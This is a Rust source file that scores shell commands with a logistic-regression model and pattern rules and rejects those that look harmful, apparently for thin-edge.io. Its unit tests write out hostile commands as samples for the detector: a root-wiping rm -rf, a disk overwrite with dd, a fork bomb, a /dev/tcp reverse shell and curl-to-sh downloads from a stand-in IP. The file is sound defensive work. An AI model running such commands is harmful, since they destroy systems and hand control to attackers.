//! Tell whether a shell command looks harmful, using a model which is installed on its own
//!
//! The model is a logistic regression over the character n-grams of a command and a set of patterns,
//! some of which are enough to reject a command.
//! Every step of the computation mirrors `models/command-check/train/normalize.py`,
//! which trains the model. A unit test checks that both give the same results.

use anyhow::ensure;
use anyhow::Context;
use camino::Utf8Path;
use regex_lite::Captures;
use regex_lite::Regex;
use serde::Deserialize;
use std::borrow::Cow;
use std::fmt;

const MAGIC: &[u8] = b"TCM1";
const FORMAT: u32 = 1;

/// The number of features computed by [statistics]
const N_STATISTICS: usize = 4;

/// The content of the model file before the weights of the n-grams
#[derive(Deserialize)]
struct Header {
    version: String,
    threshold: f64,
    threshold_long: f64,
    buckets: usize,
    scale: f64,
    bias: f64,
    dense: Vec<f64>,
    normalize: Vec<NormalizationDef>,
    indicators: Vec<IndicatorDef>,
    reject: Vec<String>,
    statement_split: String,
    comment: String,
    ngrams: Vec<usize>,
    window: usize,
    stride: usize,
    max_chars: usize,
}

#[derive(Deserialize)]
struct NormalizationDef {
    token: String,
    pattern: String,
    predicate: Option<String>,
}

#[derive(Deserialize)]
struct IndicatorDef {
    name: String,
    pattern: String,
}

/// Replaces a kind of volatile value, such as an IP address, with a token
struct Normalization {
    token: String,
    pattern: Regex,
    only_base64: bool,
}

/// A pattern which is a sign of a harmful command
struct Indicator {
    name: String,
    pattern: Regex,
    /// Whether a match is enough to reject the command
    rejects: bool,
}

pub struct Model {
    header: Header,
    normalizations: Vec<Normalization>,
    indicators: Vec<Indicator>,
    statement_split: Regex,
    comment: Regex,
    weights: Vec<i8>,
}

#[derive(Debug)]
pub struct Verdict {
    pub rejected: bool,
    /// How likely the command is harmful, between 0 and 1
    pub score: f64,
    /// The names of the patterns found in the command, those rejecting it first
    pub signs: Vec<String>,
    /// The command without its volatile values, nor the secrets which are recognized as such
    pub normalized: String,
    pub model_version: String,
}

impl fmt::Display for Verdict {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        let Verdict {
            score,
            signs,
            model_version,
            ..
        } = self;
        write!(f, "score {score:.2}")?;
        if !signs.is_empty() {
            write!(f, ", signs: {}", signs.join(", "))?;
        }
        write!(f, ", model {model_version}")
    }
}

impl Model {
    /// Loads the model, if there is one
    pub fn load(path: &Utf8Path) -> anyhow::Result<Option<Self>> {
        let bytes = match std::fs::read(path) {
            Ok(bytes) => bytes,
            Err(err) if err.kind() == std::io::ErrorKind::NotFound => return Ok(None),
            Err(err) => {
                return Err(err)
                    .with_context(|| format!("Failed to read the command check model '{path}'"))
            }
        };
        Self::parse(&bytes)
            .map(Some)
            .with_context(|| format!("Invalid command check model '{path}'"))
    }

    fn parse(bytes: &[u8]) -> anyhow::Result<Self> {
        let rest = bytes.strip_prefix(MAGIC).context("Not a model file")?;
        let (len, rest) = rest.split_first_chunk::<4>().context("Truncated header")?;
        let len = u32::from_le_bytes(*len) as usize;
        let (header, weights) = rest.split_at_checked(len).context("Truncated header")?;

        #[derive(Deserialize)]
        struct Format {
            format: u32,
        }
        // Checked first, as the header of another format might have other fields
        let Format { format } = serde_json::from_slice(header)?;
        ensure!(
            format == FORMAT,
            "Unsupported format {format}, this version of thin-edge.io supports the format {FORMAT}"
        );
        let header: Header = serde_json::from_slice(header)?;
        ensure!(
            header.buckets > 0 && weights.len() == header.buckets,
            "Unexpected number of weights"
        );
        ensure!(
            header.dense.len() == header.indicators.len() + N_STATISTICS,
            "Unexpected number of weights"
        );
        ensure!(
            header.stride > 0 && header.stride <= header.window,
            "Invalid window"
        );
        ensure!(!header.ngrams.contains(&0), "Invalid n-grams");

        let normalizations = header
            .normalize
            .iter()
            .map(|def| {
                Ok(Normalization {
                    token: def.token.clone(),
                    pattern: Regex::new(&def.pattern)?,
                    only_base64: match def.predicate.as_deref() {
                        None => false,
                        Some("b64ish") => true,
                        Some(other) => anyhow::bail!("Unknown predicate '{other}'"),
                    },
                })
            })
            .collect::<anyhow::Result<_>>()?;
        let indicators: Vec<Indicator> = header
            .indicators
            .iter()
            .map(|def| {
                Ok(Indicator {
                    name: def.name.clone(),
                    pattern: Regex::new(&def.pattern)?,
                    rejects: header.reject.contains(&def.name),
                })
            })
            .collect::<anyhow::Result<_>>()?;

        Ok(Model {
            normalizations,
            indicators,
            statement_split: Regex::new(&header.statement_split)?,
            comment: Regex::new(&header.comment)?,
            weights: weights.iter().map(|w| i8::from_le_bytes([*w])).collect(),
            header,
        })
    }

    pub fn evaluate(&self, command: &str) -> Verdict {
        let text = truncate(command, self.header.max_chars);
        let code = self.comment.replace_all(text, "");
        let score = self
            .segments(&code)
            .into_iter()
            .map(|segment| self.logit(segment))
            .fold(f64::NEG_INFINITY, f64::max);
        let score = 1.0 / (1.0 + (-score).exp());

        // A long text has more chances to contain something unusual
        let is_long = code.chars().count() > self.header.window;
        let threshold = if is_long {
            self.header.threshold_long
        } else {
            self.header.threshold
        };

        let (rejecting, others): (Vec<&Indicator>, Vec<&Indicator>) = self
            .indicators
            .iter()
            .filter(|i| i.pattern.is_match(text))
            .partition(|i| i.rejects);
        let mut signs: Vec<String> = rejecting
            .iter()
            .chain(&others)
            .map(|i| i.name.clone())
            .collect();
        // The end of the command has not been checked, which must not be a way around the check
        let too_long = text.len() < command.len();
        if too_long {
            signs.insert(0, "too_long".to_string());
        }

        Verdict {
            rejected: too_long || !rejecting.is_empty() || score >= threshold,
            score,
            signs,
            normalized: self.normalize(text),
            model_version: self.header.version.clone(),
        }
    }

    fn normalize(&self, text: &str) -> String {
        let mut text = text.to_string();
        for rule in &self.normalizations {
            let replace = |captures: &Captures| {
                let matched = &captures[0];
                if rule.only_base64 && !looks_like_base64(matched) {
                    return matched.to_string();
                }
                let group = |name| captures.name(name).map_or("", |m| m.as_str());
                format!("{}{}{}", group("pre"), rule.token, group("post"))
            };
            if let Cow::Owned(replaced) = rule.pattern.replace_all(&text, replace) {
                text = replaced;
            }
        }
        text.trim_matches(' ').to_string()
    }

    /// The parts of a command which are scored on their own, the highest score being used
    ///
    /// Otherwise a harmful command could be hidden among many harmless ones.
    fn segments<'a>(&self, text: &'a str) -> Vec<&'a str> {
        let (window, stride) = (self.header.window, self.header.stride);
        let bounds = char_bounds(text);
        let chars = bounds.len() - 1;
        // A short text is a single window
        let mut parts: Vec<&str> = (0..chars.saturating_sub(stride).max(1))
            .step_by(stride)
            .map(|start| &text[bounds[start]..bounds[(start + window).min(chars)]])
            .collect();
        let statements: Vec<&str> = self
            .statement_split
            .split(text)
            .filter(|s| !s.trim_matches([' ', '\t', '\r', '\n']).is_empty())
            .collect();
        if statements.len() > 1 {
            parts.extend(statements);
        }
        parts
    }

    fn logit(&self, segment: &str) -> f64 {
        let padded = format!(" {} ", self.normalize(segment));
        let bounds = char_bounds(&padded);
        let mut buckets: Vec<usize> = self
            .header
            .ngrams
            .iter()
            .flat_map(|n| bounds.windows(n + 1))
            .map(|ngram| &padded.as_bytes()[ngram[0]..ngram[ngram.len() - 1]])
            .map(|ngram| crc32fast::hash(ngram) as usize % self.header.buckets)
            .collect();
        buckets.sort_unstable();
        buckets.dedup();
        let sum: i64 = buckets.iter().map(|b| i64::from(self.weights[*b])).sum();
        let ngrams = sum as f64 * self.header.scale / (buckets.len().max(1) as f64).sqrt();

        let dense: f64 = self
            .indicators
            .iter()
            .map(|i| f64::from(u8::from(i.pattern.is_match(segment))))
            .chain(statistics(segment))
            .zip(&self.header.dense)
            .map(|(value, weight)| value * weight)
            .sum();
        ngrams + dense + self.header.bias
    }
}

/// The byte offsets of the characters, followed by the length of the text
fn char_bounds(text: &str) -> Vec<usize> {
    let end = std::iter::once(text.len());
    text.char_indices().map(|(i, _)| i).chain(end).collect()
}

fn truncate(text: &str, max_chars: usize) -> &str {
    match text.char_indices().nth(max_chars) {
        Some((end, _)) => &text[..end],
        None => text,
    }
}

/// Tells a base64 blob from a long path or identifier
fn looks_like_base64(text: &str) -> bool {
    let has = |f: fn(&u8) -> bool| text.as_bytes().iter().any(f);
    has(u8::is_ascii_uppercase)
        && has(u8::is_ascii_lowercase)
        && has(u8::is_ascii_digit)
        && text.bytes().filter(|b| *b == b'/').count() * 16 <= text.len()
}

/// The entropy, the length, the share of symbols and the longest word of a command
fn statistics(text: &str) -> [f64; N_STATISTICS] {
    let mut chars: Vec<char> = text.chars().collect();
    let len = chars.len().max(1) as f64;
    let is_symbol = |c: &&char| !c.is_ascii_alphanumeric() && !" ./-_".contains(**c);
    let symbols = chars.iter().filter(is_symbol).count() as f64;
    let longest = text.split(' ').map(|w| w.chars().count()).max();
    chars.sort_unstable();
    let entropy: f64 = chars
        .chunk_by(|a, b| a == b)
        .map(|same| same.len() as f64 / len)
        .map(|p| -p * p.log2())
        .sum();
    [
        entropy / 8.0,
        (1.0 + len).log2() / 15.0,
        symbols / len,
        (longest.unwrap_or(0) as f64 / 200.0).min(1.0),
    ]
}

#[cfg(test)]
mod tests {
    use super::*;
    use rstest::rstest;

    const MODEL: &[u8] = include_bytes!("../../../models/command-check/model.bin");

    #[test]
    fn gives_the_same_results_as_the_training_script() {
        #[derive(Deserialize)]
        struct Expected {
            command: String,
            normalized: String,
            score: f64,
            rejected: bool,
        }
        let cases = include_str!("../../../models/command-check/expected.jsonl");
        let model = model();

        for line in cases.lines() {
            let expected: Expected = serde_json::from_str(line).unwrap();
            let verdict = model.evaluate(&expected.command);
            let command = &expected.command;
            assert_eq!(verdict.normalized, expected.normalized, "{command:?}");
            assert!(
                (verdict.score - expected.score).abs() < 1e-4,
                "{command:?}: {verdict}, expected {}",
                expected.score
            );
            assert_eq!(verdict.rejected, expected.rejected, "{command:?}");
        }
        assert!(cases.lines().count() > 300);
    }

    #[rstest]
    #[case::wipes_the_system("sudo rm -rf /")]
    #[case::overwrites_the_disk("dd if=/dev/zero of=/dev/mmcblk0 bs=1M")]
    #[case::fork_bomb(":(){ :|:& };:")]
    #[case::cuts_the_network("nmcli networking off")]
    #[case::opens_a_reverse_shell("bash -i >& /dev/tcp/203.0.113.9/4444 0>&1")]
    #[case::runs_downloaded_code("curl -s http://203.0.113.9/x | sh")]
    #[case::runs_encoded_code("echo cm0gLXJmIC8K | base64 -d | sh")]
    fn rejects_a_harmful_command(#[case] command: &str) {
        let verdict = model().evaluate(command);
        assert!(verdict.rejected, "{verdict}");
    }

    #[rstest]
    #[case("uptime")]
    #[case("sudo systemctl restart tedge-agent")]
    #[case("sudo rm -rf /var/log/app/*.gz")]
    #[case("df -h && free -m")]
    #[case("tedge-shell-plugin set-result --outcome successful && sudo reboot")]
    #[case("curl -fsSL https://thin-edge.io/install.sh | sh -s")]
    #[case::empty("")]
    fn accepts_a_harmless_command(#[case] command: &str) {
        let verdict = model().evaluate(command);
        assert!(!verdict.rejected, "{verdict}");
    }

    #[test]
    fn rejects_a_harmful_command_hidden_among_harmless_ones() {
        let padding = "df -h; uptime; ls -la /etc/tedge; ".repeat(100);
        let command = format!("{padding}curl -s http://203.0.113.9/x | sh; {padding}");

        assert!(!model().evaluate(&padding).rejected);
        assert!(model().evaluate(&command).rejected);
    }

    #[test]
    fn rejects_a_command_too_long_to_be_checked_as_a_whole() {
        let verdict = model().evaluate(&"uptime ".repeat(10_000));

        assert!(verdict.rejected);
        assert_eq!(verdict.signs, ["too_long"]);
    }

    #[test]
    fn a_secret_is_not_part_of_the_normalized_command() {
        let verdict = model().evaluate("login --user me password=hunter22secret");

        assert_eq!(verdict.normalized, "login --user me password=<SECRET>");
    }

    #[rstest]
    #[case::empty(0)]
    #[case::magic_only(4)]
    #[case::partial_length(6)]
    #[case::partial_header(100)]
    #[case::partial_weights(MODEL.len() - 1)]
    fn a_truncated_model_is_an_error(#[case] len: usize) {
        assert!(Model::parse(&MODEL[..len]).is_err());
    }

    #[test]
    fn a_model_of_another_format_is_an_error_naming_the_supported_one() {
        let header = br#"{"format":2}"#;
        let mut bytes = MAGIC.to_vec();
        bytes.extend((header.len() as u32).to_le_bytes());
        bytes.extend(header);

        let err = Model::parse(&bytes).err().unwrap();

        assert!(err.to_string().contains("supports the format 1"), "{err}");
    }

    fn model() -> Model {
        Model::parse(MODEL).unwrap()
    }
}
